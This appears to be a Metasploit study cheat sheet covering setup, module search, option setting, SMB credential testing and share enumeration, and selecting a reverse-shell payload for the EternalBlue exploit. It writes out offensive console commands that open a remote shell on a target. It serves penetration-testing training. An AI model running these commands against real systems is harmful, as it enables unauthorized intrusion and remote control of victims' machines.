- - -
# 1. Metasploit Basics (first-time setup)

## 1.1 Start/Enable PostgreSQL

```bash
# Check if PostgreSQL is running; if not, start it
sudo systemctl status postgresql
sudo systemctl start postgresql

# Enable PostgreSQL to start at boot
sudo systemctl enable postgresql
```
## 1.2 Initialize the Metasploit database (one time)

```bash
# `msfdb` – Metasploit's database management wrapper
# `init` – Initializes the DB, creates users, sets environment
msfdb init
```
## 1.3 Launch Metasploit

```bash
msfconsole
```
## 1.4 Quick summary

```bash
sudo systemctl status postgresql       # Check DB status
sudo systemctl start postgresql        # Start DB if down
sudo systemctl enable postgresql       # Optional: start on boot
msfdb init                             # One-time DB setup
msfconsole                             # Launch Metasploit
db_status                              # (inside msfconsole) verify DB is connected
```

- - -
# 2. Search & Select Modules

## 2.1 Search modules

```bash
# Within Metasploit:
search type:auxiliary scanner   # Filter by module type (auxiliary) and keyword "scanner"
search type:auxiliary name:smb  # Filter by type + module name contains "smb"
search type:exploit             # Filter by module type "exploit"
search type:exploit name:smb    # Filter by type + name contains "smb"
```
## 2.2 Select module (index vs path)

```bash
# Example search:
msf6 > search type:exploit name:smb

Matching Modules
================
#   Name                                                           Disclosure Date  Rank   Check  Description
-   ----                                                           ---------------  ----   -----  -----------
0   exploit/windows/smb/ms07_029_msdns_zonename                    2007-04-12       manual No     MS07-029 Microsoft DNS RPC Service extractQuotedChar() Overflow (SMB)
1     _ target: Automatic (2000 SP0-SP4, 2003 SP0-SP2)             .                .      .      .
2     _ target: Windows 2000 Server SP0-SP4+ English               .                .      .      .
3     _ target: Windows 2000 Server SP0-SP4+ French                .                .      .      .

use 0     # Select module index 0 from results
use 1     # Select module index 1 from results (if that's a module row)
```

**Clarification:** `use <index>` selects a **module** from the search results. The numbered “target” entries you see **under a module** are chosen later with:

```bash
set TARGET <n>   # Choose a specific target profile after `use <module>`
```

**Select via full path (bypasses index numbers):**

```bash
use exploit/windows/smb/ms07_029_msdns_zonename
```

- - -
# 3. Show/Set Options

## 3.1 Show options

```bash
show options     # Show basic options for the selected module
show advanced    # Show advanced options for the selected module
```
## 3.2 Set common parameters

```bash
# Adjust the scanner/exploit options
set RHOSTS <ip>      # Remote targets (single, list, or range)
set RPORT <port>     # Remote port for the service
set LHOST <ip>       # Local host (listener/callback)
set LPORT <port>     # Local port (listener/callback)
```

- - -
# 4. SMB Tasks

## 4.1 SMB login (username/password)

```bash
use auxiliary/scanner/smb/smb_login
set SMBUser <un>     # Set username
set SMBPass <pw>     # Set password
# (Also set RHOSTS/RPORT as needed, then run)
```
## 4.2 Enumerate SMB shares

```bash
msfconsole
use auxiliary/scanner/smb/smb_enumshares
show options
# Tailor options (e.g., RHOSTS, SMBUser/SMBPass if needed)
run        # or: exploit
```
## 4.3 Specify/Enumerate SMB Versions

```bash
use auxiliary/scanner/smb/smb_version
show advanced
# Use 'set' to tweak negotiation/transport if exposed;
# Note: this module enumerates SMB dialect/version; most exploit modules auto-negotiate.
```

*(Your original: “use 'set' to select the version, but most exploits choose automatically” — corrected grammar retained as intent.)*

- - -
# 5. Select Non-Meterpreter Payloads

```bash
use exploit/windows/smb/ms17_010_eternalblue
show payloads

# Choose something NOT containing 'meterpreter', for example:
# windows/x64/shell/reverse_tcp
# windows/shell_bind_tcp
# generic/shell_reverse_tcp

set PAYLOAD windows/x64/shell/reverse_tcp
# Then set required options (LHOST/LPORT/RHOSTS/etc.) and run
```

- - -
## Red Team Thought Process
- **DB & performance:** Ensure `db_status` is connected to speed up searches and loot storage.
- **Minimize noise:** Search and validate with auxiliary modules before running exploits.
- **Creds handling:** Test SMB creds in scanners (`smb_login`) before brute-force; keep wordlists local and scoped.
- **Targets vs modules:** Select the correct module, then the correct `TARGET` profile to match the victim OS/build.
- **Artifacts:** Know where logs/loot are written (`~/.msf4/`), and what actions will be visible on the target/network.

- - -
